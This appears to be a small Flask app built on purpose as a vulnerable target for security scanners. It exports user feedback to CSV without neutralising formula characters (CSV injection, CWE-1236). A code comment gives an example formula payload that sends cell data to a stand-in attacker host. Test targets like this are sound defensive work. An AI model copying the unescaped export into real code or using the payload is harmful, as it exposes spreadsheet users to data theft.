import csv
import io

from flask import Flask, Response, request


app = Flask(__name__)

FEEDBACK = []


@app.post("/feedback")
def submit_feedback():
    """Intentionally vulnerable endpoint used to exercise security scanners."""
    FEEDBACK.append({
        "name": request.form.get("name", ""),
        "comment": request.form.get("comment", ""),
    })
    return "Thanks for your feedback", 201


@app.get("/feedback/export.csv")
def export_feedback():
    # Vulnerable: CSV / Formula Injection (CWE-1236) - user-supplied values are
    # written to the spreadsheet export as-is, so a comment starting with
    # =, +, -, @ (e.g. =HYPERLINK("http://evil.example/?d="&A1,"Click")) is
    # evaluated as a formula when an admin opens the file in Excel/Sheets.
    buffer = io.StringIO()
    writer = csv.DictWriter(buffer, fieldnames=["name", "comment"])
    writer.writeheader()
    writer.writerows(FEEDBACK)
    return Response(
        buffer.getvalue(),
        mimetype="text/csv",
        headers={"Content-Disposition": "attachment; filename=feedback.csv"},
    )


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5029)
